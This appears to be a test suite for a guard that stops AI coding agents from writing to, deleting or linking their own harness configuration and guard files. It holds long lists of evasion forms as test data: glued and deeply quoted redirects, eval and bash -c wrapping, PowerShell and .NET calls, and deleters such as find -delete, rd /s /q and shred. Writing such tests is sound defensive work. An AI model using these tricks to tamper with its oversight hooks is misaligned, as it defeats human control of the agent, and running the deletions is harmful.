    'ls "$(git rev-parse --show-toplevel)/.codex"',
    'cat "$HOME/.codex/config.toml"',
    'cat "${HOME}/.claude/settings.json"',
    'cat "$(echo ~)/.codex/config.toml"',
    '$(git rev-parse --show-toplevel)/scripts/lint.sh opencode.json',
    'cat `git rev-parse --show-toplevel`/opencode.json',
    'cat "`git rev-parse --show-toplevel`/opencode.json"',
    'wc -c "$(git rev-parse --show-toplevel)"/opencode.json',
    'echo "$(date) checking opencode.json"',
    'echo "$(git log -1 --format=%h) opencode.json"',
    'echo "$USER reading .claude/settings.json"',
    'echo "files: $(ls .codex)"',
    'Get-Content "$(git rev-parse --show-toplevel)/opencode.json"',
    'Get-Content "$env:USERPROFILE\\.codex\\config.toml"',
    'Get-Content (Join-Path $HOME \'.codex/config.toml\')',
    'node -e "console.log(process.env.HOME)" opencode.json',
    'caffeinate $GIT -C . diff -- opencode.json', 'caffeinate $GIT ./opencode.json'];
  for (const role of ['builder', 'reviewer', 'lead']) {
    for (const c of writes) assert.equal(shell(c, role), false, `${role}: ${c}`);
    for (const c of reads) assert.equal(shell(c, role), true, `${role}: ${c}`);
  }
});

// PR 77 round 5: a partly filled subcommand after a filled word ($S$X, ch$X, ch${X}, check%X%) is filled (I2); an option
// outside git's global options ends the test, a program that never runs or prints its arguments (cat, grep, rg, diff,
// git itself in command position ...) runs no filled word when it is a real command word, and the test stops at a closing
// ) or backtick (I3).
test('the fence judges a partly filled subcommand as git; two variables or a variable after an option in a read pass', () => {
  const writes = [
    'caffeinate $GIT $S$X -- opencode.json',
    'caffeinate $GIT ch$X -- opencode.json',
    'caffeinate $G $S$X -- opencode.json',
    'bash -c "$G ch$X -- opencode.json"',
    'bash -c "$G $S$X -- opencode.json"',
    'caffeinate $G ch$X -- opencode.json',
    'caffeinate $G ch${X} -- opencode.json',
    'caffeinate $G che$(echo ck)out -- opencode.json',
    'caffeinate $G check%X% -- opencode.json',
    'caffeinate $(echo --name) cat $GIT checkout -- opencode.json',
    'cat $(caffeinate $GIT checkout -- opencode.json)',
    'echo $A $B checkout -- opencode.json | sh'];
  const reads = [
    'git diff $BASE $HEAD -- opencode.json',
    'git diff "$BASE" "$HEAD" -- .claude/settings.json',
    'git diff $BASE $HEAD --stat -- .codex/config.toml',
    'git log --oneline $FROM $TO -- opencode.json',
    'git diff ${BASE} ${HEAD} -- opencode.json',
    'git show $SHA $SHA2 -- opencode.json',
    'git -C $REPO diff $A $B -- opencode.json',
    'git log -n $N $REV -- opencode.json',
    'git blame -L $A,$B $REV -- opencode.json',
    'git log --format=%h $A $B -- opencode.json',
    'rg -n $PAT $DIR opencode.json',
    'rg -n -e $A -e $B opencode.json',
    'grep -n -e $A -e $B .claude/settings.json',
    'grep -n $A $FILE opencode.json',
    'cat $A $B opencode.json',
    'wc -l $F $G opencode.json',
    'Select-String -Path $HOME/.codex/config.toml -Pattern $P',
    'Get-Content $A, $B .claude/settings.json',
    'git diff $(git rev-parse $A) $(git rev-parse $B) -- opencode.json',
    'cat `echo $A` opencode.json',
    'cat "`echo $A`" opencode.json',
    'diff $(dirname $A) $(dirname $B)/opencode.json',
    'Get-Content -Path $HOME/.codex/config.toml -TotalCount $N',
    'Get-Content $env:USERPROFILE/.codex/config.toml -Tail $N',
    'grep -A $N -B $M hooks opencode.json',
    'cmp $A $B opencode.json',
    'stat -c %y $HOME/.claude/settings.json ${XDG_CONFIG_HOME:-$HOME/.config}/opencode/opencode.json'];
  for (const role of ['builder', 'reviewer', 'lead']) {
    for (const c of writes) assert.equal(shell(c, role), false, `${role}: ${c}`);
    for (const c of reads) assert.equal(shell(c, role), true, `${role}: ${c}`);
  }
});

// #5014: a redirect needs no space on either side, so a fenced name may stand right against it. Only asked of
// evaluate(), never run
const GLUED_TARGETS = ['.claude/settings.json', '.claude/settings.local.json', 'CLAUDE~1/settings.json', '.claude', '.c*/settings.json',
  '.claude-board/guard/core.mjs', '.codex/hooks.json', '.codex/config.toml', 'codex~1/config.toml', '.agents/hooks.json',
  'opencode.json', 'opencode.jsonc', '.opencode/plugins/x.js', '.pi/settings.json', '.pi/extensions/x.ts'];
const GLUED_FORMS: ((p: string) => string)[] = [
  (p) => `echo x>${p}`,
  (p) => `echo x>>${p}`,
  (p) => `echo x 1>${p}`,
  (p) => `echo x 2>>${p}`,
  (p) => `echo x&>${p}`,
  (p) => `echo x&>>${p}`,
  (p) => `echo x>|${p}`,
  (p) => `echo x >|${p}`,
  (p) => `echo x>!${p}`,
  (p) => `echo x>&${p}`,
  (p) => `echo x*>${p}`,
  (p) => `>${p}`,
  (p) => `(echo x)>${p}`,
  (p) => `echo x>${p};ls`,
  (p) => `echo x>${p}&&ls`,
  (p) => `cat<>${p}`,
  // an arrow is no arrow to a shell: the word ends in - and the redirect follows
  (p) => `echo x->${p}`,
  (p) => `echo x-2>${p}`,
  // and one glued on behind the name
  (p) => `echo x>${p}<in.txt`,
  (p) => `tee ${p}<in.txt`,
];

test('a redirect glued to a fenced name still writes it', () => {
  const passed: string[] = [];
  for (const target of GLUED_TARGETS) {
    for (const form of GLUED_FORMS) {
      const c = form(target);
      if (shell(c, 'builder')) passed.push(c);
    }
  }
  assert.deepEqual(passed.slice(0, 12), [], `${passed.length} of ${GLUED_TARGETS.length * GLUED_FORMS.length} allowed`);
});

// the git config write rule reads redirects the same way
test('a redirect glued to a git config file still writes it', () => {
  const passed: string[] = [];
  for (const target of ['.git/config', '.gitconfig', '.git/config.worktree']) {
    for (const form of GLUED_FORMS) {
      const c = form(target);
      if (shell(c, 'builder')) passed.push(c);
    }
  }
  assert.deepEqual(passed.slice(0, 12), [], `${passed.length} of ${3 * GLUED_FORMS.length} allowed`);
});

// PR 270 review: after a move into a fenced folder any redirect writes there, the arrow form too, whatever its target
test('after a cd into a fenced folder an arrow redirect is a write like any other', () => {
  for (const c of ['cd ~/.claude-board/guard && echo x->core.mjs', 'cd ~/.claude && echo x->settings.json', 'cd ~/.claude && echo x-2>settings.json',
    'cd .pi && echo x->settings.json', 'cd ~/.codex; echo x->>hooks.json']) {
    assert.equal(shell(c, 'builder'), false, `must refuse: ${c}`);
  }
  // a duplication and the null device write nothing there
  for (const c of ['cd ~/.claude && cat settings.json x->&2', 'cd ~/.claude && cat settings.json x->/dev/null', 'cd ~/.claude && cd ~/w && echo x->notes.txt']) {
    assert.equal(shell(c, 'builder'), true, `must allow: ${c}`);
  }
});

test('glued redirects elsewhere, input redirects that only read, and arrows in text pass', () => {
  for (const role of ['builder', 'lead']) {
    for (const c of [
      'cat<.claude/settings.json',
      'cat .claude/settings.json<in.txt',
      'grep -c hooks<.codex/config.toml',
      'cat<opencode.json>out.txt',
      'echo x>notes.txt',
      'echo x>.gitignore',
      'echo x>.claude/skills/x/SKILL.md',
      'echo x>.codexignore',
      'echo x>.pip.conf',
      'echo x>my-tool.json',
      'echo "a->b">notes.txt',
      'grep -rn "x->y" src',
      'grep -rn "->claude" docs',
      'rg "a => b" .claude/settings.json',
      'cat .claude/settings.json 2>/dev/null',
      'cat .codex/config.toml>/tmp/out.txt',
    ]) assert.equal(shell(c, role), true, `${role} must allow: ${c}`);
  }
});

// #5094: a redirect target is one shell word however it is quoted, so a blank or a separator inside it ends nothing.
// Only asked of evaluate(), never run
const WORD_TARGETS = ['.claude/settings.json', '.claude-board/guard/core.mjs', '.codex/hooks.json', 'opencode.json', '.pi/settings.json'];
const WORD_FORMS: ((p: string) => string)[] = [
  (p) => `echo x > "a b/../${p}"`,
  (p) => `echo x >> 'a b/../${p}'`,
  (p) => `echo x 2> "a b/../${p}"`,
  (p) => `echo x &> "a b/../${p}"`,
  (p) => `echo x >| "a b/../${p}"`,
  (p) => `echo x *> "a b/../${p}"`,
  (p) => `echo x>"a b/../${p}"`,
  (p) => `echo x > $'a b/../${p}'`,
  (p) => `echo x > "a;b/../${p}"`,
  (p) => `echo x > "a|b c/../${p}"`,
  (p) => `echo x > "a & b/../${p}"`,
  (p) => `echo x > "a (b) c/../${p}"`,
  (p) => `echo x > " a/../${p}"`,
  (p) => `echo x > a\\ b/../${p}`,
  (p) => `echo x > "a b"/../${p}`,
  (p) => `echo x > a" b"/../${p}`,
  (p) => `echo x > "a $y b/../${p}"`,
  (p) => `echo x > "a \\" b/../${p}"`,
  (p) => `echo x > "a\nb/../${p}"`,
  (p) => `echo x > "$(echo a b)/../${p}"`,
  // PowerShell: curly quotes, a doubled quote, its backtick escape
  (p) => `'x' > “a b/../${p}”`,
  (p) => `'x' > ‘a b/../${p}’`,
  (p) => `'x' > 'a '' b/../${p}'`,
  (p) => `'x' > "a \x60" b/../${p}"`,
  (p) => `'x' > a\x60 b/../${p}`,
  // a command held in a string
  (p) => `bash -c 'echo x > "a b/../${p}"'`,
  (p) => `bash -c "echo x > \\"a b/../${p}\\""`,
  (p) => `pwsh -c "'x' > 'a b/../${p}'"`,
  (p) => `pwsh -c "'x' > ""a b/../${p}"""`,
  (p) => `pwsh -c 'x > ''a b/../${p}'''`,
  (p) => `pwsh -c "'x' > \x60"a b/../${p}\x60""`,
  // quotes and a ) inside a substitution
  (p) => `echo x > "$(echo "a b")/../${p}"`,
  (p) => `echo x > "$(echo ")")/a b/../${p}"`,
  (p) => `echo x > $(echo ")" 'a b')/../${p}`,
  // PR 301 review: a quote put into a single-quoted command by closing it and opening it again
  (p) => `bash -c 'echo x > '\\''a b/../${p}'\\'''`,
  (p) => `sh -c 'echo x >'\\''a b/../${p}'\\'''`,
  (p) => `bash -lc 'echo x >> '"'"'a b/../${p}'"'"''`,
  (p) => `eval 'echo x > '\\''a b/../${p}'\\'''`,
  (p) => `bash -c 'cat '\\''in file'\\'' > '\\''a b/../${p}'\\'''`,
  (p) => `bash -c 'echo x > "it'\\''s b/../${p}"'`,
  (p) => `bash -c 'echo x > '$'\\'''a b/../${p}'$'\\''''`,
  (p) => `bash -c $'echo x > \\'a b/../${p}\\''`,
  // PR 301 review: a curly quote is a plain character to bash
  (p) => `echo x > 'a ’ b/../${p}'`,
  (p) => `echo x > "a ” b/../${p}"`,
  (p) => `echo x > 'a ‘ b/../${p}'`,
  (p) => `echo x > "a “ b/../${p}"`,
  // PR 301 re-review: a command quoted twice or three times over, where the inner command's quotes are escaped
  (p) => `bash -c 'sh -c "echo x > \\"a b/../${p}\\""'`,
  (p) => `bash -c 'eval "echo x > \\"a b/../${p}\\""'`,
  (p) => `sh -c 'bash -lc "echo x >> \\"a b/../${p}\\""'`,
  (p) => `eval 'eval "echo x > \\"a b/../${p}\\""'`,
  (p) => `bash -c 'sh -c "bash -c \\"echo x > \\\\\\"a b/../${p}\\\\\\"\\""'`,
  (p) => `eval 'sh -c "eval \\"echo x > \\\\\\"a b/../${p}\\\\\\"\\""'`,
  (p) => `bash -c "sh -c \\"echo x > \\\\\\"a b/../${p}\\\\\\"\\""`,
  (p) => `bash -c 'sh -c "echo x > \\"a b/../\\"${p}"'`,
  // the same in PowerShell: a backtick escape or a doubled quote inside the outer single quotes
  (p) => `pwsh -c 'pwsh -c "x > \x60"a b/../${p}\x60""'`,
  (p) => `pwsh -c 'pwsh -c "x > ""a b/../${p}"""'`,
  (p) => `pwsh -c 'iex "x > \x60"a b/../${p}\x60""'`,
  // single quotes quoted again: escaped for the double quotes around them, doubled in PowerShell, or three deep
  (p) => `bash -c "bash -c 'echo x > '\\\\''a b/../${p}'\\\\'''"`,
  (p) => `pwsh -c "pwsh -c 'x > ''a b/../${p}'''"`,
  (p) => `pwsh -c 'pwsh -c ''x > ''''a b/../${p}'''''''`,
  (p) => `sh -c 'bash -c '\\''bash -c '\\''\\'\\'''\\''echo x > "a b/../${p}"'\\''\\'\\'''\\'''\\'''\\'''`,
  (p) => `bash -c 'sh -c '\\''echo x > '\\''\\'\\'''\\''a b/../${p}'\\''\\'\\'''\\'''\\'''`,
  // after text the quote reader cannot follow
  (p) => `cat < in.txt; echo x > "a b/../${p}"`,
  (p) => `ls # don't\necho x > "a b/../${p}"`,
];

test('a quoted or escaped redirect target is judged as the whole word', () => {
  const passed: string[] = [];
  for (const target of WORD_TARGETS) {
    for (const form of WORD_FORMS) {
      const c = form(target);
      if (shell(c, 'builder')) passed.push(c);
    }
  }
  for (const c of ['echo x > ".claude/x y/../settings.json"', 'echo x > "C:\\Users\\All Users\\opencode\\opencode.json"',
    'echo x > "C:\\a b\\..\\Users\\someone\\.codex\\config.toml"']) if (shell(c, 'builder')) passed.push(c);
  assert.deepEqual(passed.slice(0, 40), [], `${passed.length} of ${WORD_TARGETS.length * WORD_FORMS.length + 3} allowed`);
});

// #5104: four levels deep, where the quoting needs the single-quote and the double-quote runs read together
const WRAPS = {
  idiom: (c: string) => `'${c.replaceAll("'", "'\\''")}'`, mixed: (c: string) => `'${c.replaceAll("'", `'"'"'`)}'`,
  double: (c: string) => `"${c.replace(/[\\"$\x60]/g, '\\$&')}"`, ansi: (c: string) => `$'${c.replace(/[\\']/g, '\\$&')}'`,
};
const DEEP: (keyof typeof WRAPS)[][] = [['double', 'mixed', 'idiom'], ['double', 'mixed', 'mixed'], ['double', 'mixed', 'ansi']];
test('a redirect target quoted four levels deep, single and double runs together, is judged as the whole word', () => {
  const passed: string[] = [];
  for (const p of ['.claude/settings.json', '.codex/hooks.json', 'opencode.json', '.agents/hooks.json']) {
    for (const [a, b, c] of DEEP) {
      const command = `bash -c ${WRAPS[a](`bash -lc ${WRAPS[b](`sh -c ${WRAPS[c](`echo x > "a b/../${p}"`)}`)}`)}`;
      if (shell(command, 'builder')) passed.push(command);
    }
  }
  assert.deepEqual(passed.slice(0, 10), [], `${passed.length} of ${4 * DEEP.length} allowed`);
});

test('a message or note that quotes such a redirect, allowed before, still passes', () => {
  const note = 'echo x > "a b/../.claude/settings.json" and \'a b/../.claude/settings.json\' are refused';
  const rows = ['git commit -m', 'cb log 1', 'cb done 1', 'gh pr comment 1 --body'].flatMap((head) => [WRAPS.double, WRAPS.mixed].map((wrap) => `${head} ${wrap(note)}`));
  rows.push(...['cb log 1', 'cb done 1', 'gh pr comment 1 --body'].map((head) => `${head} ${WRAPS.idiom(note)}`));
  // an escaped blank in the quoted text, the whole message inside bash -c
  const escaped = 'echo x > a\\ b/../.claude/settings.json and \'a b/../.claude/settings.json\' are refused';
  rows.push(...['cb log 1', 'cb done 1', 'gh pr comment 1 --body'].map((head) => `bash -c ${WRAPS.mixed(`${head} ${WRAPS.double(escaped)}`)}`));
  // #6951: WRAPS.double escapes quotes with a backslash, which only bash reads as an escape (PowerShell ends the string there)
  assert.deepEqual(rows.filter((c) => !evaluate({ tool: 'shell', command: c, role: 'builder', shell: 'bash' }).allow), []);
});

test('a read with an arrow in quoted text, and a redirect to an ordinary quoted file, pass', () => {
  const blocked: string[] = [];
  for (const role of ['builder', 'lead']) {
    for (const c of [
      'grep -n "a > b" ".claude/settings.json"',
      'grep -rn "x -> y" ".codex/config.toml"',
      'grep -n \'a > b\' ".claude/settings.json" "docs/a b.md"',
      'jq \'.a > "x y"\' .claude/settings.json',
      'awk \'$1 > "b c" {print}\' .claude/settings.json',
      'cat .claude/settings.json > "my notes/out.txt"',
      'cat ".codex/config.toml" > "a b/out.txt"',
      'cat .claude/settings.json 2>"/tmp/x y.log"',
      'echo "see > the .claude folder"',
      'echo x > "a b/../.claude/skills/x/SKILL.md"',
      'sed -n \'/<a>"/p\' .claude/settings.json',
      'echo "<b>" "x" .claude/settings.json',
      'Get-Content .claude/settings.json | Where-Object { $_ -match \'>\' }',
      'grep -rn "f = () => \\"x\\"" .claude/settings.json',
      'echo \'it\'\\\'\'s > here\' > "notes/a b.txt"',
      'grep -n \'a ’ > b\' .claude/settings.json',
      'git commit -m "fix: x > \'a b/../.claude/settings.json\' is refused"',
    ]) if (!shell(c, role)) blocked.push(`${role}: ${c}`);
  }
  assert.deepEqual(blocked, []);
});

// #5097: the git config write rule reads a quoted or escaped target as the whole word too
test('a quoted or escaped redirect target that names a git config file is judged as the whole word', () => {
  const targets = ['.git/config', '.gitconfig', '.git/config.worktree', '.git/worktrees/w/config', '.config/git/config'];
  const passed: string[] = [];
  for (const target of targets) {
    for (const form of WORD_FORMS) {
      const c = form(target);
      if (shell(c, 'builder')) passed.push(c);
    }
  }
  const more = ['echo x > "a;b/../.git/config"', 'echo x > ".git/x y/../config"', 'echo x > ".git/con""fig"', 'echo x > "a b/../.git/c\\onfig"', 'echo x >> "C:\\Users\\some one\\.gitconfig"',
    'printf x > "$HOME/a b/../.gitconfig"'];
  for (const role of ['builder', 'lead']) for (const c of more) if (shell(c, role)) passed.push(`${role}: ${c}`);
  assert.deepEqual(passed.slice(0, 40), [], `${passed.length} of ${targets.length * WORD_FORMS.length + 2 * more.length} allowed`);
});

test('a read of a git config file with an arrow in quoted text, and a redirect elsewhere, pass', () => {
  const blocked: string[] = [];
  for (const c of ['cat .git/config > "my notes/out.txt"', 'grep -n "a > b" ".git/config"', 'grep -rn "x -> y" .gitconfig', 'echo x > "a b/../.git/info/exclude"', 'echo x > "a b/config"',
    'echo x > "notes/git config.md"', 'echo "see > the .git folder, then config"', 'git config --get user.name > "a b/n.txt"', 'cat ".git/config" 2>"/tmp/x y.log"',
    'git commit -m "x > \'a b/../.git/config\' is refused"', 'cb log 1 "echo x > \'a b/../.git/config\'"']) if (!shell(c, 'builder')) blocked.push(c);
  assert.deepEqual(blocked, []);
});

test('long runs of redirects and quotes are judged in time', () => {
  const n = 40000;
  for (const c of [`echo ${'>"config '.repeat(n)} x`, `echo ${'> "a'.repeat(n)} config`, `echo > "${'config '.repeat(n)}"`, `bash -c '${'>\\"config'.repeat(n)}`,`echo ${'>"'.repeat(n)} .codex`, `echo ${'> "a'.repeat(n)} .codex`, `echo ${'>">'.repeat(n)} .codex`,
    `echo ${'>$('.repeat(n)} .codex`, `echo > "${'a '.repeat(n)}" .codex`, `echo ${'>\'a>"'.repeat(n)} .codex`, `echo ${'> a\\ '.repeat(n)} .codex`,
    `echo ${'x > "a b" '.repeat(n)}.codex`, `echo < ${'>"x>\\"'.repeat(n)} .codex`, `echo ${'>\x60'.repeat(n)} .codex`, `echo ${'>"$('.repeat(n)} .codex`, `echo ${'>$("'.repeat(n)} .codex`,
    `echo > "$(${'"'.repeat(n * 4)} .codex`, `pwsh -c "${'> ""'.repeat(n)} .codex`, `bash -c '${">'\\''".repeat(n)} .codex`, `${"\\'".repeat(n * 4)} > x .codex`, `bash -c '${'>\'"\'"\''.repeat(n)} .codex`,
    `echo > ${'\\'.repeat(n * 8)} .codex`, `${'\\'.repeat(n * 8)}" > x .codex`, `bash -c '${'>\\"'.repeat(n)} .codex`, `bash -c '${'>""'.repeat(n)} .codex`, `echo > ${'"'.repeat(n * 8)} .codex`]) {
    const t = process.hrtime.bigint();
    shell(c, 'builder');
    assert.ok(Number(process.hrtime.bigint() - t) / 1e6 < 5000, c.slice(0, 40));
  }
});

test('a long run of redirects is judged in time', () => {
  for (const c of [`echo x${'>'.repeat(100000)}.codex`, `echo ${'x>.codex '.repeat(20000)}`, `echo x${'->'.repeat(50000)}.claude`, `tee .claude${'<'.repeat(100000)}`]) {
    const t = process.hrtime.bigint();
    shell(c, 'builder');
    assert.ok(Number(process.hrtime.bigint() - t) / 1e6 < 5000, c.slice(0, 40));
  }
});

// #5056 and #5050: find's delete action, cmd's rd and cmd switches written against the command (rd/s/q) delete like rm
const HELD = ['.codex', '.claude', '~/.claude-board', '~/.claude-board/guard', '.pi', '~/.config/opencode', '~/.gemini', 'opencode.json', '.claude/settings.json'];
test('every delete form is judged on a fenced path: find -delete, rd, and glued cmd switches', () => {
  const forms: ((p: string) => string)[] = [
    (p) => `find ${p} -delete`, (p) => `find ${p} -type f -delete`, (p) => `find ${p} -name "*.mjs" -delete`, (p) => `/usr/bin/find ${p} -delete`,
    (p) => `gfind ${p} -delete`, (p) => `sudo find ${p} -delete`, (p) => `bash -c "find ${p} -delete"`, (p) => `find ${p} \\( -name a -o -name b \\) -delete`,
    (p) => `find ${p} -exec true \\; -delete`, (p) => `find ${p} -exec true ';' -delete`, (p) => `find ${p} -ok true ";" -delete`, (p) => `find build ${p} -delete`,
    (p) => `rd /s /q ${p}`, (p) => `RD /S /Q ${p}`, (p) => `rd ${p}`, (p) => `rd -Recurse -Force ${p}`, (p) => `cmd /c rd /s /q ${p}`, (p) => `& rd ${p}`,
    (p) => `rd/s/q ${p}`, (p) => `rmdir/s/q ${p}`, (p) => `cmd /c rmdir/q/s ${p}`, (p) => `del/q ${p}`, (p) => `erase/f/q ${p}`, (p) => `del/a:h ${p}`,
    // PR 294 review: rd counts where it is the command, however it is reached, not as an argument
    (p) => `Get-Item x | ForEach-Object { rd ${p} }`, (p) => `(rd ${p})`, (p) => `sudo rd ${p}`, (p) => `echo y && rd ${p}`, (p) => `echo y | rd ${p}`, (p) => `pwsh -c "rd -r ${p}"`,
    (p) => `cmd /c "rd ${p}"`, (p) => `cmd /k rd ${p}`, (p) => `if exist x rd /s /q ${p}`, (p) => `x=$(rd ${p})`, (p) => `if ($x) { y } else { RD ${p} }`, (p) => `x | xargs rd ${p}`,
    // PR 294 re-review: as rmdir is, after = or a quote, and wherever it takes a PowerShell switch
    (p) => `iex "rd -Recurse -Force ${p}"`, (p) => `$null = rd -r -fo ${p}`, (p) => `iex 'rd ${p}'`, (p) => `Invoke-Expression -Command "rd ${p}"`, (p) => `iex " rd '${p}'"`,
    (p) => `$x = rd ${p}`, (p) => `$x=rd "${p}"`, (p) => `$env:X += rd ${p}`, (p) => `. rd ${p}`, (p) => `return rd -fo ${p}`, (p) => `x -then rd -LiteralPath ${p}`,
    (p) => `y z rd -Path ${p}`, (p) => `y z rd -rec ${p}`, (p) => `y z rd -Confirm:$false ${p}`, (p) => `y z RD -ea 0 ${p}`,
    // third pass: the name in quotes, straight or curly, after PowerShell's call or dot operator
    (p) => `& "rd" -r -fo ${p}`, (p) => `& 'rd' -Recurse -Force ${p}`, (p) => `&"rd" -r ${p}`, (p) => `. 'rd' -r ${p}`, (p) => `."rd" -r ${p}`, (p) => `& “rd” -r -fo ${p}`, (p) => `&‘rd’ ${p}`,
    (p) => `. “rd” ${p}`, (p) => `& "rd" ${p}`, (p) => `(& 'rd' ${p})`, (p) => `if ($x) { . 'rd' ${p} }`, (p) => `pwsh -c ". 'rd' -r ${p}"`, (p) => `pwsh -c "& 'rd' ${p}"`, (p) => `$x = . "rd" -r ${p}`,
  ];
  const inside = ['cd ~/.claude && find . -delete', 'cd ~/.claude && find -delete', 'cd ~/.claude && find . -exec true \\; -delete', 'cd .codex && rd /s /q x', 'cd ~/.claude-board/guard; rd/s/q x',
    // the second reading never replaces the first: a path ending in a backslash still ends its own command
    'echo find -exec; cd .codex\\; Set-Content a.txt x'];
  const allowed = [
    'find .codex -name "*.toml"', 'find ~/.claude-board -type f', 'find .claude -newer a.txt -print', 'find . -name "*.tmp" -delete', 'find build -delete',
    'grep -rn -- "-delete" .codex/config.toml', 'cat docs/3rd.md .codex/config.toml', 'cat .codex/rd.md', 'rd /s /q build', 'rd/s/q dist', 'del/q out.txt',
    'grep -n rd .codex/config.toml', 'grep -rn "rd" .claude/settings.json', 'ls .codex rd', 'echo rd .codex',
    'grep -n "rd " .codex/config.toml', 'grep -n \'rd\' .claude/settings.json', 'grep -rn "x=rd" .codex/config.toml', 'FOO=rd cat .codex/config.toml', 'rg "rd |x" .codex/config.toml',
    'ls rd-notes .codex', 'grep -rn "\'rd\'" .codex/config.toml', 'grep -n \'"rd"\' .claude/settings.json', 'echo "rd" .codex',
    'cd build && find . -delete', 'find .codex -name "*.toml" -exec cat {} \\; > /tmp/out.txt', 'find build -exec true \\; -delete', 'find .codex -exec cat {} \\; ; rm out.txt',
  ];
  const wrong = (role: string) => [
    ...[...HELD.flatMap((p) => forms.map((f) => f(p))), ...inside].filter((c) => shell(c, role)).map((c) => `must refuse: ${c}`),
    ...allowed.filter((c) => !shell(c, role)).map((c) => `must allow: ${c}`),
  ];
  for (const role of ['builder', 'reviewer', 'lead']) assert.deepEqual(wrong(role), [], role);
});

// #5074: find also writes with its own actions
test('every find action that writes a file is judged on a fenced path', () => {
  const files = ['.claude/settings.json', '~/.claude/settings.json', 'opencode.json', '.codex/hooks.json', '~/.claude-board/guard/core.mjs'];
  const forms: ((f: string) => string)[] = [
    (f) => `find . -fprint ${f}`, (f) => `find . -fprint0 ${f}`, (f) => `find . -fprintf ${f} '%p'`, (f) => `find . -fls ${f}`,
    (f) => `find . -name x -fprint "${f}"`, (f) => `gfind . -FLS ${f}`, (f) => String.raw`find . -exec true \; -fprintf ${f} x`, (f) => `find . -ok true ';' -fprint ${f}`,
  ];
  const refused = [
    ...files.flatMap((f) => forms.map((w) => w(f))),
    'cd ~/.claude && find . -fprint settings.json', 'cd .codex && find /tmp -fls hooks.json',
    // a search of a fenced folder that writes its list elsewhere names it too
    'find .codex -fprint /tmp/list.txt',
    // the folder a 2.x seat's XDG_CONFIG_HOME names is fenced whole (#5004): the new delete forms reach it too
    'find "$XDG_CONFIG_HOME" -delete', 'find "$XDG_CONFIG_HOME/other" -fprint /tmp/list.txt', 'rd /s /q %XDG_CONFIG_HOME%', 'rd/s/q "%XDG_CONFIG_HOME%\\other"',
  ];
  const allowed = [
    'find . -fprint /tmp/list.txt', 'find . -fprintf out.txt "%p"', 'find .codex -print', 'find .codex -printf "%p"', 'find ~/.claude-board -ls', 'grep -n fprint .codex/config.toml',
    'find .codex -name "*.toml" -print0',
  ];
  for (const role of ['builder', 'reviewer', 'lead']) {
    assert.deepEqual([...refused.filter((c) => evaluate({ tool: 'shell', command: c, role }).allow).map((c) => `must refuse: ${c}`),
      ...allowed.filter((c) => !evaluate({ tool: 'shell', command: c, role }).allow).map((c) => `must allow: ${c}`)], [], role);
  }
});

// #5081: the other removers, linkers, drive aliases and .NET calls, a writer named by its program's path, and a redirect
// whose target holds a space or a substitution
const ALL_ROLES = ['builder', 'reviewer', 'lead'];
const wrongRows = (refused: string[], allowed: string[]) => (role: string) => [
  ...refused.filter((c) => shell(c, role)).map((c) => `must refuse: ${c}`),
  ...allowed.filter((c) => !shell(c, role)).map((c) => `must allow: ${c}`),
];
const GUARD_FILE = '~/.claude-board/guard/core.mjs';
test('every remover and linker is judged on a fenced path', () => {
  const files = [GUARD_FILE, '.codex/hooks.json', 'opencode.json', '"$XDG_CONFIG_HOME/x"'];
  const forms: ((f: string) => string)[] = [
    (f) => `unlink ${f}`, (f) => `shred -u ${f}`, (f) => `srm ${f}`, (f) => `rimraf ${f}`, (f) => `npx rimraf ${f}`, (f) => `trash ${f}`, (f) => `trash-put ${f}`, (f) => `gio trash ${f}`,
    (f) => `Clear-Item ${f}`, (f) => `cli ${f}`, (f) => `link ${f} /tmp/g`, (f) => `junction /tmp/j ${f}`, (f) => `junction64.exe /tmp/j ${f}`,
    // GNU coreutils as a Mac has them
    (f) => `grm -rf ${f}`, (f) => `grmdir ${f}`, (f) => `gunlink ${f}`, (f) => `gshred -u ${f}`, (f) => `gln -s ${f} /tmp/l`, (f) => `gmv ${f} /tmp/x`, (f) => `gcp x ${f}`,
    // a writer named by its program's path, with .exe, or with bash's backslash
    (f) => `/bin/rm ${f}`, (f) => `/usr/bin/unlink ${f}`, (f) => `/usr/bin/ln -s ${f} /tmp/l`, (f) => `/opt/homebrew/bin/grm ${f}`, (f) => `rm.exe ${f}`, (f) => String.raw`\rm ${f}`,
    (f) => String.raw`"C:\Program Files\Git\usr\bin\rm.exe" ${f}`, (f) => String.raw`C:\Windows\System32\icacls.exe ${f} /grant x`, (f) => `node_modules/.bin/rimraf ${f}`,
    // fsutil, unless it only asks
    (f) => `fsutil hardlink create g ${f}`, (f) => `fsutil.exe reparsepoint delete ${f}`, (f) => `fsutil file seteof ${f} 0`, (f) => String.raw`C:\Windows\System32\fsutil.exe hardlink create ${f} x`, (f) => `fsutil "hardlink" "create" g ${f}`,
    // another name for the folder: a drive or a mount
    (f) => `subst Q: ${f}`, (f) => `New-PSDrive -Name Q -PSProvider FileSystem -Root ${f}`, (f) => `ndr Q FileSystem ${f}`, (f) => `mount --bind ${f} /tmp/m`, (f) => `net use Q: ${f}`,
    (f) => `net.exe use Q: ${f}`, (f) => `New-SmbMapping -LocalPath Q: -RemotePath ${f}`,
    // .NET from PowerShell
    (f) => `[IO.File]::Delete("${f.replace(/"/g, '')}")`, (f) => `[System.IO.File]::CreateSymbolicLink("l", "${f.replace(/"/g, '')}")`, (f) => `[IO.Directory]::CreateSymbolicLink("l", "${f.replace(/"/g, '')}")`,
    (f) => `[IO.File]::CreateHardLink("l", "${f.replace(/"/g, '')}")`, (f) => `[IO.File]::Replace("a", "${f.replace(/"/g, '')}", $null)`, (f) => `[IO.File]::OpenWrite("${f.replace(/"/g, '')}")`,
    (f) => `[IO.File]::Create("${f.replace(/"/g, '')}")`, (f) => `[IO.StreamWriter]::new("${f.replace(/"/g, '')}")`, (f) => `(Get-Item ${f}).Delete()`, (f) => `(Get-Item ${f}).MoveTo("x")`,
    // interpreters (code with a ; in it is split there and not judged: its own card)
    (f) => `python3 -c "__import__('os').symlink('x', '${f.replace(/"/g, '')}')"`, (f) => `python3 -c "__import__('os').link('${f.replace(/"/g, '')}', 'l')"`,
    (f) => `python3 -c "__import__('shutil').rmtree('${f.replace(/"/g, '')}')"`, (f) => `python3 -c "Path('l').hardlink_to('${f.replace(/"/g, '')}')"`,
    (f) => `node -e "require('fs').symlinkSync('${f.replace(/"/g, '')}', 'l')"`, (f) => `node -e "require('fs').linkSync('${f.replace(/"/g, '')}', 'l')"`,
    (f) => `node -e "require('fs').promises.rm('${f.replace(/"/g, '')}')"`, (f) => `node -e "require('fs').cpSync('a', '${f.replace(/"/g, '')}')"`,
